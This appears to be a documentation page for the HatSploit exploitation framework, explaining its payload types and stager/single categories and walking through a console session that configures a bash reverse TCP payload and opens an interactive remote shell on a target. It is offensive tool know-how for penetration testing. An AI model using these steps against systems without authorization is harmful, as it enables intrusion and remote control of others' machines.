## About Payloads

HatSploit payloads intended to be sent to the target after successful module execution, if a module has the ability to send payloads. Payloads has three types - `one_side`, `reverse_tcp` and `bind_tcp`.

* `one_side` - payload intended to be sent to the target with no response.
* `reverse_tcp` - payload intended to be sent to the target with expected response in form of reverse tcp connection.
* `bind_tcp` - payload intended to be sent to the target, and the handler knows that it should connect to the executed payload.

Also, payloads have two categories - `stager` and `single`.

* `stager` (staged payload) - executable files should be sent through sent methods, which means that stagers touch the disk.
* `single` (single payload) - just one line command should be sent, which means that singles does not touch the disk.

For learning how to write HatSploit payloads: [[Writing Payloads]]

## Using Payload

For using payload with a module, you should not use the `use` command or something like this, just do `set PAYLOAD <payload>` if the module has a `PAYLOAD` option available (get a list of module options - `show options`).

```
(hsf)> use exploit/unix/stager/reverse_tcp
[*] Using default payload unix/generic/bash_reverse_tcp...
(hsf: exploit: Reverse TCP Stager)> show options
 
Module Options (exploit/unix/stager/reverse_tcp):
 
    Option     Value                            Required    Description                 
    ------     -----                            --------    -----------                 
    FOREVER    no                               no          Start listener forever.     
    PAYLOAD    unix/generic/bash_reverse_tcp    yes         Payload to use.             
    SRVHOST    0.0.0.0                          yes         Local host to listen on.    
    SRVPORT    8888                             yes         Local port to listen on.    
 
 
Payload Options (unix/generic/bash_reverse_tcp):
 
    Option    Value            Required    Description    
    ------    -----            --------    -----------    
    LHOST     192.168.2.110    yes         Local host.    
    LPORT     8888             yes         Local port.    
 
(hsf: exploit: Reverse TCP Stager)>
```

As we can see, the module has a pre-configured payload in it - `unix/generic/bash_reverse_tcp`. `unix/generic/bash_reverse_tcp` - a payload that intended to be sent to the target after getting a reverse shell connection.

As you can see, the payload has its own options, they can be set by using the `set` command (like module options).

```
Payload Options (unix/generic/bash_reverse_tcp):
 
    Option    Value            Required    Description    
    ------    -----            --------    -----------    
    LHOST     192.168.2.110    yes         Local host.    
    LPORT     8888             yes         Local port.
```

Let's run this module and wait for reverse shell connections after the connection will be accepted, the module will send our configured payload to a target.

```
(hsf: exploit: Reverse TCP Stager)> run -j
[*] Configuring unix/generic/bash_reverse_tcp payload...
[*] Generating payload...
[*] Running module as a background job...
[i] Module started as a background job 0.
[*] Listening on port 8888...        
[*] Connecting to 192.168.2.110...   
[*] Establishing connection...       
[*] Listening on port 8888...        
[*] Connecting to 192.168.2.110...   
[*] Establishing connection...       
[+] Session 0 opened!                
(hsf: exploit: Reverse TCP Stager)> sessions -i unix 0
[*] Interacting with session 0...
[+] Interactive connection spawned!
[i] Type commands below.

sh -i
sh: no job control in this shell
sh-3.2$ 
```

As you can see, after the payload has been sent, session `0` was opened. This is an example of the `reverse_tcp` payload, it just sent a reverse tcp connection and HatSploit handled it and saved it as a session.

Learn about sessions - [[Sessions Management]]